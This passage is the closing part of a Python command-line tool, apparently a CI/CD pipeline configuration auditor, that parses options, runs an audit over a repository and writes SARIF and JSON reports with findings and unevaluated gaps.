    return 2 if res.gaps else 0


def main(argv: Optional[Sequence[str]] = None) -> int:
    ap = argparse.ArgumentParser(prog="cnapp_pipeline_audit",
                                 description="Audit CI/CD pipeline configuration.")
    ap.add_argument("path", help="repository root to audit")
    ap.add_argument("--sarif", help="write SARIF 2.1.0 here")
    ap.add_argument("--json", dest="json_out", help="write the JSON report here")
    ap.add_argument("--fail-on", default="HIGH", choices=SEVERITIES[:4])
    args = ap.parse_args(argv)
    if not os.path.isdir(args.path):
        print(f"error: {args.path} is not a directory", file=sys.stderr)
        return 2
    res = audit_tree(args.path)
    if args.sarif:
        with open(args.sarif, "w", encoding="utf-8") as fh:
            json.dump(to_sarif(res), fh, indent=2)
    if args.json_out:
        with open(args.json_out, "w", encoding="utf-8") as fh:
            json.dump(to_json(res), fh, indent=2)
    for f in res.findings:
        print(f"{f.severity:8} {f.rule_id:7} {f.file}:{f.line}  {f.message}")
    for g in res.gaps:
        print(f"NOT EVALUATED  {g.file}: {g.reason}")
    print(f"{len(res.files_scanned)} file(s) audited, {len(res.findings)} finding(s), "
          f"{len(res.gaps)} gap(s)")
    return exit_code(res, args.fail_on)


if __name__ == "__main__":                            # pragma: no cover
    sys.exit(main())
